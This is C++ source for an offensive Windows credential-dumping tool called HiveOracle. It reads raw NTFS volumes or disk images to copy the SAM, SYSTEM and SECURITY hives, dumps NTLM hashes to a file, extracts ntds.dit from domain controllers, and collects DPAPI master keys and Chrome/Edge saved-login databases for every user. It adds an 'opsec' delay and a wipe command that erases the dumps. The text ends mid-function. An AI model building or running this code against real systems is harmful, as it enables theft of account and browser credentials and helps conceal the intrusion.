// HiveOracle.exe — unified CLI (Phase 1–3)
// Default UX: single elevated process (direct volume / image / partition).
// Optional: chain for arb-read research.
// Researcher: @404death

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <string>
#include <vector>
#include "hiveoracle/version.h"
#include "hiveoracle/ntfs_parser.h"
#include "hiveoracle/backends.h"
#include "hiveoracle/secrets.h"

struct PackEntry {
    std::string name;
    std::string ntfs_path;
    uint64_t bytes = 0;
    std::string magic;
    std::string sha256;
    bool ok = false;
};

static void banner() {
    fwprintf(stderr,
             L"+--------------------------------------------------+\n"
             L"|  %hs %-12hs                        |\n"
             L"|  %hs\n"
             L"|  Researcher: @404death                            |\n"
             L"+--------------------------------------------------+\n\n",
             HIVEORACLE_NAME, HIVEORACLE_VERSION_STR, HIVEORACLE_TAGLINE);
}

static void usage(const wchar_t* prog) {
    fwprintf(stderr,
        L"Primary (one elevated process):\n"
        L"  %ls grab local --volume \\\\.\\C: --out out\\grab\n"
        L"      -> SAM + SYSTEM + SECURITY + hashes.txt + manifest\n"
        L"  %ls wipe --dir out\\grab     (overwrite + delete dump dir)\n"
        L"\n"
        L"Source: --volume \\\\.\\C: | --image disk.img | --device \\\\.\\PhysicalDrive0 [--part N]\n"
        L"\n"
        L"Also: info|file|pack|ls|mft|bitmap|carve|usn|meta|disk|secrets|hash|chain\n"
        L"  %ls secrets dump --system SYSTEM --sam SAM [--out hashes.txt] [--show-hashes]\n"
        L"  %ls hash --file path\n"
        L"\n"
        L"Console redacts NTLM by default; --show-hashes to print. --out files hold full hashes.\n"
        L"Global: --quiet/-q  --verbose/-v  --delay-ms N  --max-chunk N\n"
        L"Research: chain --server|--client (optional). Pipe: %ls\n"
        L"Wipe dumps after use. No LSASS.\n",
        prog, prog, prog, prog, HO_PIPE_NAME);
}

static bool eq(const wchar_t* a, const wchar_t* b) {
    return _wcsicmp(a, b) == 0;
}

static const wchar_t* get_opt(int argc, wchar_t** argv, const wchar_t* key) {
    for (int i = 0; i < argc - 1; ++i)
        if (eq(argv[i], key)) return argv[i + 1];
    return nullptr;
}

static bool has_flag(int argc, wchar_t** argv, const wchar_t* key) {
    for (int i = 0; i < argc; ++i)
        if (eq(argv[i], key)) return true;
    return false;
}

static bool ensure_dir(const std::wstring& dir) {
    if (dir.empty()) return false;
    // create nested path
    std::wstring cur;
    for (size_t i = 0; i < dir.size(); ++i) {
        wchar_t c = dir[i];
        cur.push_back(c);
        if (c == L'\\' || c == L'/' || i + 1 == dir.size()) {
            if (cur.size() >= 2) { // skip "C:" alone without slash handling carefully
                // For relative "out\local" create each component
            }
            if ((c == L'\\' || c == L'/' || i + 1 == dir.size()) && cur.size() > 0) {
                std::wstring part = cur;
                while (!part.empty() && (part.back() == L'\\' || part.back() == L'/'))
                    part.pop_back();
                if (part.size() >= 2 && part[1] == L':' && part.size() == 2) continue;
                if (!part.empty())
                    CreateDirectoryW(part.c_str(), NULL);
            }
        }
    }
    DWORD att = GetFileAttributesW(dir.c_str());
    if (att != INVALID_FILE_ATTRIBUTES && (att & FILE_ATTRIBUTE_DIRECTORY))
        return true;
    fprintf(stderr, "[-] CreateDirectory failed for out dir (err %lu)\n", GetLastError());
    return false;
}

static std::wstring join_path(const std::wstring& dir, const wchar_t* name) {
    if (dir.empty()) return name;
    wchar_t last = dir.back();
    if (last == L'\\' || last == L'/') return dir + name;
    return dir + L"\\" + name;
}

static std::string narrow(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), NULL, 0, NULL, NULL);
    std::string s(n, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, NULL, NULL);
    return s;
}

static std::string json_escape(const std::string& s) {
    std::string o;
    for (char c : s) {
        if (c == '"' || c == '\\') {
            o.push_back('\\');
            o.push_back(c);
        } else if ((unsigned char)c < 0x20) {
            char buf[8];
            sprintf_s(buf, "\\u%04x", (unsigned char)c);
            o += buf;
        } else
            o.push_back(c);
    }
    return o;
}

static uint64_t file_size_w(const std::wstring& path) {
    WIN32_FILE_ATTRIBUTE_DATA fad;
    if (!GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &fad)) return 0;
    ULARGE_INTEGER u;
    u.HighPart = fad.nFileSizeHigh;
    u.LowPart = fad.nFileSizeLow;
    return u.QuadPart;
}

static std::string peek_magic(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return {};
    char mag[4] = {};
    DWORD g = 0;
    ReadFile(h, mag, 4, &g, NULL);
    CloseHandle(h);
    if (g < 4) return {};
    std::string s;
    for (int i = 0; i < 4; ++i) {
        unsigned char c = (unsigned char)mag[i];
        if (c >= 32 && c < 127) s.push_back((char)c);
        else {
            char b[8];
            sprintf_s(b, "\\x%02x", c);
            s += b;
        }
    }
    return s;
}

static void write_manifest_json(const std::wstring& dir, const char* pack_name,
                                const std::vector<PackEntry>& entries) {
    std::wstring path = join_path(dir, L"manifest.json");
    FILE* f = nullptr;
    if (_wfopen_s(&f, path.c_str(), L"w") != 0 || !f) return;
    fprintf(f, "{\n");
    fprintf(f, "  \"tool\": \"%s\",\n", HIVEORACLE_NAME);
    fprintf(f, "  \"version\": \"%s\",\n", HIVEORACLE_VERSION_STR);
    fprintf(f, "  \"pack\": \"%s\",\n", pack_name);
    fprintf(f, "  \"note\": \"wipe after use; offline secretsdump; no LSASS\",\n");
    fprintf(f, "  \"files\": [\n");
    for (size_t i = 0; i < entries.size(); ++i) {
        const auto& e = entries[i];
        fprintf(f,
                "    {\"name\":\"%s\",\"path\":\"%s\",\"bytes\":%llu,\"magic\":\"%s\","
                "\"sha256\":\"%s\",\"ok\":%s}%s\n",
                json_escape(e.name).c_str(), json_escape(e.ntfs_path).c_str(),
                (unsigned long long)e.bytes, json_escape(e.magic).c_str(),
                json_escape(e.sha256).c_str(), e.ok ? "true" : "false",
                i + 1 < entries.size() ? "," : "");
    }
    fprintf(f, "  ]\n}\n");
    fclose(f);
    fwprintf(stderr, L"[+] wrote %ls\n", path.c_str());
}

// ---------------------------------------------------------------------------
static const wchar_t* resolve_source(int argc, wchar_t** argv) {
    if (const wchar_t* v = get_opt(argc, argv, L"--volume")) return v;
    if (const wchar_t* v = get_opt(argc, argv, L"--image")) return v;
    if (const wchar_t* v = get_opt(argc, argv, L"--device")) return v;
    return nullptr;
}

static int resolve_part(int argc, wchar_t** argv) {
    if (const wchar_t* p = get_opt(argc, argv, L"--part"))
        return _wtoi(p);
    return -1;
}

struct Session {
    bool use_pipe = false;
    VolumeFileCtx vol_ctx{};
    PipeClientCtx pipe_ctx = {INVALID_HANDLE_VALUE};
    Vol vol = {};

    bool open_source(const wchar_t* path, int part_index) {
        if (!volume_file_open_part(vol_ctx, path, part_index)) return false;
        vol.read = volume_file_read;
        vol.ctx = &vol_ctx;
        return init_volume(vol);
    }

    bool open_volume(const wchar_t* volume_path) {
        return open_source(volume_path, -1);
    }

    bool open_pipe_client(const wchar_t* volume_path_for_sanity) {
        if (!pipe_client_connect(&pipe_ctx.pipe)) return false;
        HANDLE try_vol =
            CreateFileW(volume_path_for_sanity, GENERIC_READ,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0,
                        NULL);
        if (try_vol == INVALID_HANDLE_VALUE) {
            fwprintf(stderr,
                     L"[+] (sanity) %ls unreachable (err %lu) — good for std-user demo\n",
                     volume_path_for_sanity, GetLastError());
        } else {
            fwprintf(stderr, L"[!] (sanity) CAN open %ls — elevated\n",
                     volume_path_for_sanity);
            CloseHandle(try_vol);
        }
        vol.read = pipe_client_read;
        vol.ctx = &pipe_ctx;
        use_pipe = true;
        return init_volume(vol);
    }

    void close() {
        if (use_pipe)
            pipe_client_close(pipe_ctx.pipe);
        else
            volume_file_close(vol_ctx);
    }
};

static void split_path_stream(const std::wstring& in, std::wstring& path,
                              std::wstring& stream) {
    path = in;
    stream.clear();
    // ADS: \path\file:stream  (last colon after last backslash, not drive)
    size_t slash = in.find_last_of(L"\\/");
    size_t colon = in.find(L':', slash == std::wstring::npos ? 0 : slash + 1);
    if (colon != std::wstring::npos && colon + 1 < in.size()) {
        path = in.substr(0, colon);
        stream = in.substr(colon + 1);
    }
}

static int cmd_info(Session& s) {
    fwprintf(stderr,
             L"[*] volume ready (direct mode)\n"
             L"    bytes/sector=%u  cluster=%u  mft_lcn=%llu\n"
             L"    mft_record=%u  mft_runs=%zu  mft_records~%llu\n"
             L"    total_clusters~%llu  base_offset=%llu\n"
             L"    opsec delay_ms=%u max_chunk=%u\n",
             s.vol.bytes_per_sector, s.vol.bytes_per_cluster,
             (unsigned long long)s.vol.mft_lcn, s.vol.bytes_per_mft_record,
             s.vol.mft_runs.size(), (unsigned long long)s.vol.mft_record_count,
             (unsigned long long)s.vol.total_clusters,
             (unsigned long long)s.vol_ctx.base_offset, g_ho_delay_ms,
             g_ho_max_read_chunk ? g_ho_max_read_chunk : (1u << 20));
    return 0;
}

static int cmd_disk_list(int argc, wchar_t** argv) {
    const wchar_t* path = resolve_source(argc, argv);
    if (!path) {
        fprintf(stderr, "[-] disk list needs --device or --image\n");
        return 1;
    }
    std::vector<PartInfo> parts;
    if (!disk_list_partitions(path, parts)) return 2;
    wprintf(L"index,start_lba,size_lba,type,ntfs,gpt\n");
    for (auto& p : parts) {
        wprintf(L"%u,%llu,%llu,%hs,%d,%d\n", p.index,
                (unsigned long long)p.start_lba, (unsigned long long)p.size_lba,
                p.type.c_str(), p.likely_ntfs ? 1 : 0, p.gpt ? 1 : 0);
    }
    return 0;
}

static int cmd_bitmap(Session& s, int argc, wchar_t** argv) {
    if (argc < 2 || !eq(argv[1], L"stats")) {
        fprintf(stderr, "[-] bitmap stats\n");
        return 1;
    }
    uint64_t free_c = 0, total = 0;
    if (!bitmap_stats(s.vol, free_c, total)) return 5;
    wprintf(L"total_clusters,%llu\nfree_clusters,%llu\n",
            (unsigned long long)total, (unsigned long long)free_c);
    return 0;
}

static int cmd_carve(Session& s, int argc, wchar_t** argv) {
    if (argc < 2 || !eq(argv[1], L"regf")) {
        fprintf(stderr, "[-] carve regf [--free-only|--all] [--max-hits N] [--max-clusters N]\n");
        return 1;
    }
    bool free_only = !has_flag(argc, argv, L"--all");
    if (has_flag(argc, argv, L"--free-only")) free_only = true;
    uint64_t max_hits = 32;
    uint64_t max_clusters = 0;
    if (const wchar_t* m = get_opt(argc, argv, L"--max-hits"))
        max_hits = _wcstoui64(m, nullptr, 0);
    if (const wchar_t* m = get_opt(argc, argv, L"--max-clusters"))
        max_clusters = _wcstoui64(m, nullptr, 0);
    std::vector<CarveHit> hits;
    if (!carve_regf(s.vol, hits, max_hits, free_only, max_clusters)) return 5;
    wprintf(L"cluster,byte_offset,free,magic\n");
    for (auto& h : hits) {
        wprintf(L"%llu,%llu,%d,%hs\n", (unsigned long long)h.cluster,
                (unsigned long long)h.byte_offset, h.free_cluster ? 1 : 0, h.magic);
    }
    return 0;
}

static int cmd_usn(Session& s, int argc, wchar_t** argv) {
    if (argc < 2 || !eq(argv[1], L"dump")) {
        fprintf(stderr, "[-] usn dump --out <file> [--max-mb N]\n");
        return 1;
    }
    const wchar_t* out = get_opt(argc, argv, L"--out");
    if (!out) {
        fprintf(stderr, "[-] usn dump requires --out\n");
        return 1;
    }
    uint64_t max_bytes = 64ull << 20;
    if (const wchar_t* m = get_opt(argc, argv, L"--max-mb")) {
        max_bytes = (uint64_t)_wtoi(m) << 20;
        if (!max_bytes) max_bytes = 64ull << 20;
    }
    if (!extract_usn_j(s.vol, out, max_bytes)) return 5;
    fwprintf(stderr, L"[+] USN $J -> %ls (capped)\n", out);
    return 0;
}

static int cmd_meta(Session& s, int argc, wchar_t** argv) {
    if (argc < 2) {
        fprintf(stderr, "[-] meta logfile|secure --out <file>\n");
        return 1;
    }
    const wchar_t* out = get_opt(argc, argv, L"--out");
    if (!out) {
        fprintf(stderr, "[-] meta requires --out\n");
        return 1;
    }
    if (eq(argv[1], L"logfile")) {
        uint64_t max_bytes = 64ull << 20;
        if (const wchar_t* m = get_opt(argc, argv, L"--max-mb"))
            max_bytes = (uint64_t)_wtoi(m) << 20;
        if (!extract_logfile(s.vol, out, max_bytes)) return 5;
    } else if (eq(argv[1], L"secure")) {
        if (!extract_secure(s.vol, out)) return 5;
    } else {
        fprintf(stderr, "[-] meta logfile|secure\n");
        return 1;
    }
    fwprintf(stderr, L"[+] meta -> %ls\n", out);
    return 0;
}

static void write_hashes_file(const std::wstring& path, const std::string& bootkey,
                              const std::vector<SamUserHash>& users) {
    FILE* f = nullptr;
    if (_wfopen_s(&f, path.c_str(), L"w") != 0 || !f) {
        fwprintf(stderr, L"[-] open hashes out: %ls\n", path.c_str());
        return;
    }
    fprintf(f, "# HiveOracle secrets dump\n# bootkey=%s\n# wipe after use\n",
            bootkey.c_str());
    for (auto& u : users) {
        fprintf(f, "%ls:%u:%s:%s:::\n", u.name.c_str(), u.rid, u.lm_hash.c_str(),
                u.nt_hash.c_str());
    }
    fclose(f);
    fwprintf(stderr, L"[+] wrote %ls (%zu users) — contains full hashes; wipe when done\n",
             path.c_str(), users.size());
}

// Offline — no volume required. argv[0] is subcommand name (secrets|hash|wipe).
static int cmd_secrets(int argc, wchar_t** argv) {
    if (argc < 2 || !eq(argv[1], L"dump")) {
        fprintf(stderr,
                "[-] secrets dump --system SYSTEM --sam SAM [--out hashes.txt] "
                "[--show-hashes]\n");
        return 1;
    }
    const wchar_t* sys = get_opt(argc, argv, L"--system");
    const wchar_t* sam = get_opt(argc, argv, L"--sam");
    if (!sys || !sam) {
        fprintf(stderr, "[-] need --system and --sam hive files\n");
        return 1;
    }
    bool show = has_flag(argc, argv, L"--show-hashes");
    std::vector<SamUserHash> users;
    std::string bootkey;
    if (!secrets_dump_sam(sys, sam, users, bootkey, show)) {
        fprintf(stderr, "[-] secrets dump failed\n");
        return 5;
    }
    const wchar_t* out = get_opt(argc, argv, L"--out");
    if (out) write_hashes_file(out, bootkey, users);
    return 0;
}

// Overwrite file contents then delete (best-effort wipe).
static bool wipe_file(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, NULL, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        // try delete only
        return DeleteFileW(path.c_str()) != 0;
    }
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) {
        CloseHandle(h);
        return DeleteFileW(path.c_str()) != 0;
    }
    const DWORD chunk = 1 << 20;
    std::vector<uint8_t> zero(chunk, 0);
    LARGE_INTEGER zero_li = {};
    SetFilePointerEx(h, zero_li, NULL, FILE_BEGIN);
    LONGLONG left = sz.QuadPart;
    while (left > 0) {
        DWORD n = (left > chunk) ? chunk : (DWORD)left;
        DWORD w = 0;
        if (!WriteFile(h, zero.data(), n, &w, NULL) || w != n) break;
        left -= w;
    }
    FlushFileBuffers(h);
    CloseHandle(h);
    return DeleteFileW(path.c_str()) != 0;
}

static int wipe_tree(const std::wstring& dir) {
    std::wstring pattern = dir;
    if (!pattern.empty() && pattern.back() != L'\\' && pattern.back() != L'/')
        pattern += L"\\";
    pattern += L"*";
    WIN32_FIND_DATAW fd;
    HANDLE find = FindFirstFileW(pattern.c_str(), &fd);
    if (find == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] find %ls failed: %lu\n", dir.c_str(), GetLastError());
        return 6;
    }
    int n = 0;
    do {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0)
            continue;
        std::wstring full = dir;
        if (!full.empty() && full.back() != L'\\' && full.back() != L'/')
            full += L"\\";
        full += fd.cFileName;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            wipe_tree(full);
            RemoveDirectoryW(full.c_str());
        } else {
            if (wipe_file(full)) {
                fwprintf(stderr, L"[+] wiped %ls\n", full.c_str());
                n++;
            } else
                fwprintf(stderr, L"[-] wipe failed %ls (%lu)\n", full.c_str(),
                         GetLastError());
        }
    } while (FindNextFileW(find, &fd));
    FindClose(find);
    RemoveDirectoryW(dir.c_str());
    fprintf(stderr, "[+] wipe done (%d file(s))\n", n);
    return 0;
}

static int cmd_wipe(int argc, wchar_t** argv) {
    const wchar_t* dir = get_opt(argc, argv, L"--dir");
    if (!dir) {
        fprintf(stderr, "[-] wipe --dir <directory>\n");
        return 1;
    }
    DWORD att = GetFileAttributesW(dir);
    if (att == INVALID_FILE_ATTRIBUTES || !(att & FILE_ATTRIBUTE_DIRECTORY)) {
        fwprintf(stderr, L"[-] not a directory: %ls\n", dir);
        return 1;
    }
    fprintf(stderr, "[!] wiping (overwrite+delete): %ls\n", dir);
    return wipe_tree(dir);
}

static int cmd_hash(int argc, wchar_t** argv) {
    const wchar_t* path = get_opt(argc, argv, L"--file");
    if (!path) {
        fprintf(stderr, "[-] hash --file <path>\n");
        return 1;
    }
    std::string hx;
    if (!file_sha256_hex(path, hx)) {
        fprintf(stderr, "[-] hash failed\n");
        return 5;
    }
    printf("%s  %ls\n", hx.c_str(), path);
    return 0;
}

static int cmd_file(Session& s, int argc, wchar_t** argv) {
    const wchar_t* path_arg = get_opt(argc, argv, L"--path");
    const wchar_t* recnos = get_opt(argc, argv, L"--recno");
    const wchar_t* stream_opt = get_opt(argc, argv, L"--stream");
    const wchar_t* out = get_opt(argc, argv, L"--out");
    if (!out) {
        fprintf(stderr, "[-] file requires --out\n");
        return 1;
    }

    std::wstring stream = stream_opt ? stream_opt : L"";
    uint64_t recno = 0;
    if (recnos) {
        recno = _wcstoui64(recnos, nullptr, 0);
    } else if (path_arg) {
        std::wstring path, ads;
        split_path_stream(path_arg, path, ads);
        if (!ads.empty() && stream.empty()) stream = ads;
        recno = resolve_path(s.vol, path);
        if (!recno) return 4;
    } else {
        fprintf(stderr, "[-] file requires --path or --recno\n");
        return 1;
    }

    if (!extract_file_to_path(s.vol, recno, out, stream)) return 5;
    fwprintf(stderr, L"[+] OK -> %ls\n", out);
    return 0;
}

static int pack_one(Session& s, const wchar_t* ntfs_path, const std::wstring& out_file,
                    PackEntry& pe) {
    pe.ntfs_path = narrow(ntfs_path);
    pe.ok = false;
    fwprintf(stderr, L"\n[*] pack: %ls\n", ntfs_path);
    uint64_t recno = resolve_path(s.vol, ntfs_path);
    if (!recno) return 4;
    if (!extract_file_to_path(s.vol, recno, out_file, L"")) return 5;
    pe.bytes = file_size_w(out_file);
    pe.magic = peek_magic(out_file);
    file_sha256_hex(out_file, pe.sha256);
    pe.ok = true;
    if (!pe.magic.empty())
        fprintf(stderr, "[+] magic: %s  bytes=%llu\n", pe.magic.c_str(),
                (unsigned long long)pe.bytes);
    if (!pe.sha256.empty())
        fprintf(stderr, "[+] sha256: %s\n", pe.sha256.c_str());
    return 0;
}

static int cmd_pack_local(Session& s, int argc, wchar_t** argv) {
    const wchar_t* outdir = get_opt(argc, argv, L"--out");
    if (!outdir) {
        fprintf(stderr, "[-] pack local requires --out <dir>\n");
        return 1;
    }
    std::wstring dir = outdir;
    if (!ensure_dir(dir)) return 6;

    fprintf(stderr,
            "[!] Online hive extract may be mid-write. Prefer VSS when available.\n"
            "[*] Mode: single elevated process (direct volume)\n");

    struct Item {
        const wchar_t* path;
        const wchar_t* name;
    } items[] = {
        {L"\\Windows\\System32\\config\\SAM", L"SAM"},
        {L"\\Windows\\System32\\config\\SYSTEM", L"SYSTEM"},
        {L"\\Windows\\System32\\config\\SECURITY", L"SECURITY"},
    };

    std::vector<PackEntry> entries;
    for (auto& it : items) {
        PackEntry pe;
        pe.name = narrow(it.name);
        int rc = pack_one(s, it.path, join_path(dir, it.name), pe);
        entries.push_back(pe);
        if (rc) {
            write_manifest_json(dir, "local", entries);
            fwprintf(stderr, L"[-] failed packing %ls\n", it.name);
            return rc;
        }
    }
    write_manifest_json(dir, "local", entries);
    fwprintf(stderr, L"\n[+] pack local complete -> %ls\n", dir.c_str());
    return 0;
}

// One-shot: pack local hives + offline secrets dump
static int cmd_grab_local(Session& s, int argc, wchar_t** argv) {
    const wchar_t* outdir = get_opt(argc, argv, L"--out");
    if (!outdir) {
        fprintf(stderr, "[-] grab local requires --out <dir>\n");
        return 1;
    }
    bool show = has_flag(argc, argv, L"--show-hashes");
    std::wstring dir = outdir;
    if (!ensure_dir(dir)) return 6;

    fprintf(stderr,
            "[*] grab local: pack hives + secrets (no LSASS)\n"
            "[!] Online extract may be mid-write. Prefer VSS when available.\n");

    // Reuse pack local path by synthesizing args
    int rc = cmd_pack_local(s, argc, argv);
    if (rc) return rc;

    std::wstring sys = join_path(dir, L"SYSTEM");
    std::wstring sam = join_path(dir, L"SAM");
    std::wstring hashes = join_path(dir, L"hashes.txt");

    std::vector<SamUserHash> users;
    std::string bootkey;
    fprintf(stderr, "\n[*] offline secrets dump...\n");
    if (!secrets_dump_sam(sys, sam, users, bootkey, show)) {
        fprintf(stderr, "[-] secrets dump failed (hives still in out dir)\n");
        return 5;
    }
    write_hashes_file(hashes, bootkey, users);

    std::wstring note = join_path(dir, L"README_WIPE.txt");
    FILE* f = nullptr;
    if (_wfopen_s(&f, note.c_str(), L"w") == 0 && f) {
        fprintf(f,
                "HiveOracle grab local output\n"
                "Contains credential material (hives + hashes.txt).\n"
                "Wipe when done:\n"
                "  HiveOracle.exe wipe --dir <this-directory>\n");
        fclose(f);
    }

    fwprintf(stderr,
             L"\n[+] grab local complete -> %ls\n"
             L"    files: SAM, SYSTEM, SECURITY, hashes.txt, manifest.json\n"
             L"    next:  HiveOracle.exe wipe --dir %ls\n",
             dir.c_str(), dir.c_str());
    return 0;
}

static int cmd_pack_ntds(Session& s, int argc, wchar_t** argv) {
    const wchar_t* outdir = get_opt(argc, argv, L"--out");
    if (!outdir) {
        fprintf(stderr, "[-] pack ntds requires --out <dir>\n");
        return 1;
    }
    std::wstring dir = outdir;
    if (!ensure_dir(dir)) return 6;

    fprintf(stderr,
            "[*] pack ntds (DC). On non-DC hosts ntds.dit is usually absent.\n");

    const wchar_t* ntds_paths[] = {
        L"\\Windows\\NTDS\\ntds.dit",
        L"\\Windows\\System32\\ntds.dit",
    };

    std::vector<PackEntry> entries;
    bool got_ntds = false;
    for (auto p : ntds_paths) {
        PackEntry pe;
        pe.name = "ntds.dit";
        fwprintf(stderr, L"\n[*] try %ls\n", p);
        uint64_t recno = resolve_path(s.vol, p);
        if (!recno) {
            pe.ntfs_path = narrow(p);
            pe.ok = false;
            entries.push_back(pe);
            continue;
        }
        std::wstring out = join_path(dir, L"ntds.dit");
        if (!extract_file_to_path(s.vol, recno, out, L"")) {
            pe.ok = false;
            entries.push_back(pe);
            return 5;
        }
        pe.ntfs_path = narrow(p);
        pe.bytes = file_size_w(out);
        pe.magic = peek_magic(out);
        pe.ok = true;
        entries.push_back(pe);
        got_ntds = true;
        fprintf(stderr, "[+] ntds.dit bytes=%llu magic=%s\n",
                (unsigned long long)pe.bytes, pe.magic.c_str());
        break;
    }

    if (!got_ntds) {
        write_manifest_json(dir, "ntds", entries);
        fprintf(stderr, "[-] ntds.dit not found (not a DC, or path differs)\n");
        return 4;
    }

    PackEntry sys;
    sys.name = "SYSTEM";
    int rc = pack_one(s, L"\\Windows\\System32\\config\\SYSTEM",
                      join_path(dir, L"SYSTEM"), sys);
    entries.push_back(sys);
    write_manifest_json(dir, "ntds", entries);
    if (rc) return rc;
    fwprintf(stderr, L"\n[+] pack ntds complete -> %ls\n", dir.c_str());
    fprintf(stderr, "    secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL\n");
    return 0;
}

static bool try_extract_path(Session& s, const std::wstring& ntfs_path,
                             const std::wstring& out_file, PackEntry& pe) {
    pe.ntfs_path = narrow(ntfs_path);
    pe.ok = false;
    uint64_t recno = resolve_path(s.vol, ntfs_path);
    if (!recno) return false;
    if (!extract_file_to_path(s.vol, recno, out_file, L"")) return false;
    pe.bytes = file_size_w(out_file);
    pe.magic = peek_magic(out_file);
    pe.ok = true;
    return true;
}

static int cmd_pack_collect(Session& s, int argc, wchar_t** argv) {
    const wchar_t* outdir = get_opt(argc, argv, L"--out");
    if (!outdir) {
        fprintf(stderr, "[-] pack collect requires --out <dir>\n");
        return 1;
    }
    std::wstring dir = outdir;
    if (!ensure_dir(dir)) return 6;

    fprintf(stderr,
            "[*] pack collect: best-effort DPAPI + browser DBs (no decrypt)\n");

    std::vector<PackEntry> entries;
    std::vector<MftNameHit> users;
    uint64_t users_rec = resolve_path(s.vol, L"\\Users");
    if (!users_rec) {
        fprintf(stderr, "[-] \\Users not found\n");
        write_manifest_json(dir, "collect", entries);
        return 4;
    }
    if (!list_directory(s.vol, users_rec, users)) return 5;

    for (auto& u : users) {
        if (!u.is_directory) continue;
        if (eq(u.name.c_str(), L".") || eq(u.name.c_str(), L"..")) continue;
        if (eq(u.name.c_str(), L"Public") || eq(u.name.c_str(), L"Default") ||
            eq(u.name.c_str(), L"Default User") ||
            eq(u.name.c_str(), L"All Users"))
            continue;

        std::wstring base = L"\\Users\\" + u.name;
        std::wstring user_out = join_path(dir, u.name.c_str());
        ensure_dir(user_out);

        struct T {
            const wchar_t* rel;
            const wchar_t* out_name;
        } targets[] = {
            {L"\\AppData\\Roaming\\Microsoft\\Protect", L"Protect"},
            {L"\\AppData\\Local\\Google\\Chrome\\User Data\\Local State",
             L"Chrome_Local_State"},
            {L"\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
             L"Chrome_Login_Data"},
            {L"\\AppData\\Local\\Microsoft\\Edge\\User Data\\Local State",
             L"Edge_Local_State"},
            {L"\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Login Data",
             L"Edge_Login_Data"},
        };

        for (auto& t : targets) {
            std::wstring full = base + t.rel;
            // Protect is a directory — list and pull files one level of SIDs
            if (wcsstr(t.rel, L"\\Protect") && !wcsstr(t.rel, L".")) {
                uint64_t prot = resolve_path(s.vol, full);
                if (!prot) continue;
                std::vector<MftNameHit> sids;
                if (!list_directory(s.vol, prot, sids)) continue;
                std::wstring prot_out = join_path(user_out, L"Protect");
                ensure_dir(prot_out);
                for (auto& sid : sids) {
                    if (!sid.is_directory) continue;
                    std::wstring sid_path = full + L"\\" + sid.name;
                    uint64_t sid_rec = resolve_path(s.vol, sid_path);
                    if (!sid_rec) continue;
                    std::vector<MftNameHit> keys;
                    if (!list_directory(s.vol, sid_rec, keys)) continue;
                    std::wstring sid_out = join_path(prot_out, sid.name.c_str());
                    ensure_dir(sid_out);
                    for (auto& k : keys) {
                        if (k.is_directory) continue;
                        std::wstring kpath = sid_path + L"\\" + k.name;
                        std::wstring kout = join_path(sid_out, k.name.c_str());
                        PackEntry pe;
                        pe.name = narrow(u.name + L"/Protect/" + sid.name + L"/" + k.name);
                        if (try_extract_path(s, kpath, kout, pe)) {
                            fwprintf(stderr, L"[+] %ls\n", kpath.c_str());
                            entries.push_back(pe);
                        }
                    }
                }
                continue;
            }

            PackEntry pe;
            pe.name = narrow(u.name + L"/" + t.out_name);
            std::wstring outf = join_path(user_out, t.out_name);
            if (try_extract_path(s, full, outf, pe)) {
                fwprintf(stderr, L"[+] %ls (%llu bytes)\n", full.c_str(),
                         (unsigned long long)pe.bytes);
                entries.push_back(pe);
            }
        }
    }

    write_manifest_json(dir, "collect", entries);
    fprintf(stderr, "[+] pack collect: %zu file(s)\n", entries.size());
    return entries.empty() ? 4 : 0;
}

static int cmd_ls(Session& s, int argc, wchar_t** argv) {
    const wchar_t* path = get_opt(argc, argv, L"--path");
    if (!path) {
        fprintf(stderr, "[-] ls requires --path\n");
        return 1;
    }
    uint64_t rec = resolve_path(s.vol, path);
    if (!rec) return 4;
    std::vector<MftNameHit> kids;
    if (!list_directory(s.vol, rec, kids)) return 5;
    wprintf(L"recno,type,name,size\n");
    for (auto& h : kids) {
        wprintf(L"%llu,%ls,%ls,%llu\n", (unsigned long long)h.recno,
                h.is_directory ? L"dir" : L"file", h.name.c_str(),
                (unsigned long long)h.real_size);
    }
    return 0;
}

static int cmd_mft_find(Session& s, int argc, wchar_t** argv) {
    const wchar_t* name = get_opt(argc, argv, L"--name");
    if (!name) {
        fprintf(stderr, "[-] mft find requires --name\n");
        return 1;
    }
    bool all = has_flag(argc, argv, L"--all");
    uint64_t maxr = 0;
    if (const wchar_t* m = get_opt(argc, argv, L"--max"))
        maxr = _wcstoui64(m, nullptr, 0);

    std::vector<MftNameHit> hits;
    if (!mft_find_name(s.vol, name, hits, !all, maxr)) {
        fprintf(stderr, "[-] no hits\n");
        return 4;
    }
    wprintf(L"recno,name,parent,size,flags,dir\n");
    for (auto& h : hits) {
        wprintf(L"%llu,%ls,%llu,%llu,0x%04x,%d\n", (unsigned long long)h.recno,
                h.name.c_str(), (unsigned long long)h.parent_ref,
                (unsigned long long)h.real_size, h.flags, h.is_directory ? 1 : 0);
    }
    return 0;
}

static int cmd_mft_list(Session& s, int argc, wchar_t** argv) {
    uint64_t maxr = 10000;
    if (const wchar_t* m = get_opt(argc, argv, L"--max"))
        maxr = _wcstoui64(m, nullptr, 0);
    std::wstring sub;
    if (const wchar_t* ssub = get_opt(argc, argv, L"--substr")) sub = ssub;
    bool inc_del = has_flag(argc, argv, L"--deleted") || has_flag(argc, argv, L"--include-deleted");

    std::vector<MftNameHit> hits;
    if (!mft_list(s.vol, hits, maxr, sub, inc_del)) return 5;
    wprintf(L"recno,name,parent,size,flags,dir,in_use\n");
    for (auto& h : hits) {
